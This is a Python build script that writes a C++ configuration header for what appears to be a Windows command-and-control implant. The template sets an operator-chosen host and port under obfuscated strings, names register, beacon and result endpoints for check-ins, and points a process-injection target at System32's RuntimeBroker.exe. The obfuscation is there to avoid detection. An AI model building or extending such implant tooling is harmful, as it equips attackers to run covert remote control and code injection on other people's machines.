#!/usr/bin/env python3
import argparse
import os

TEMPLATE = '''#pragma once
#include <windows.h>
#include <wininet.h>
#include "crt/Mystring.h"
#include "crt/MyWstring.h"
#include "Utils/obfuscate.h"

#define LHOST                AY_OBFUSCATE(L"{host}")
#define LPORT                {port}
#define REGISTER_ENDPOINT    AY_OBFUSCATE(L"/register")
#define BEACON_ENDPOINT      AY_OBFUSCATE(L"/beacon")
#define RESULT_ENDPOINT      AY_OBFUSCATE(L"/result")
#define INJECT_PATH          AY_OBFUSCATE(L"C:\\\\Windows\\\\System32\\\\RuntimeBroker.exe")

struct AgentConfig {{
    MyString       AgentID;
    const wchar_t* HOST;
    INTERNET_PORT  PORT;
    const wchar_t* RegisterEndpoint;
    const wchar_t* BeaconLoopEndpoint;
    const wchar_t* ResultEndpoint;
    const wchar_t* pathToInject;
}};

AgentConfig GetAgentConfig();
'''


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--host", required=True)
    p.add_argument("--port", required=True, type=int)
    p.add_argument("--out", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "core", "AgentConfig.h"))
    a = p.parse_args()
    content = TEMPLATE.format(host=a.host, port=a.port)
    d = os.path.dirname(a.out)
    if d and not os.path.exists(d):
        os.makedirs(d, exist_ok=True)
    with open(a.out, "w", encoding="utf-8") as f:
        f.write(content)
    print(f"[+] AgentConfig.h -> {a.out}  ({a.host}:{a.port})")


if __name__ == "__main__":
    main()
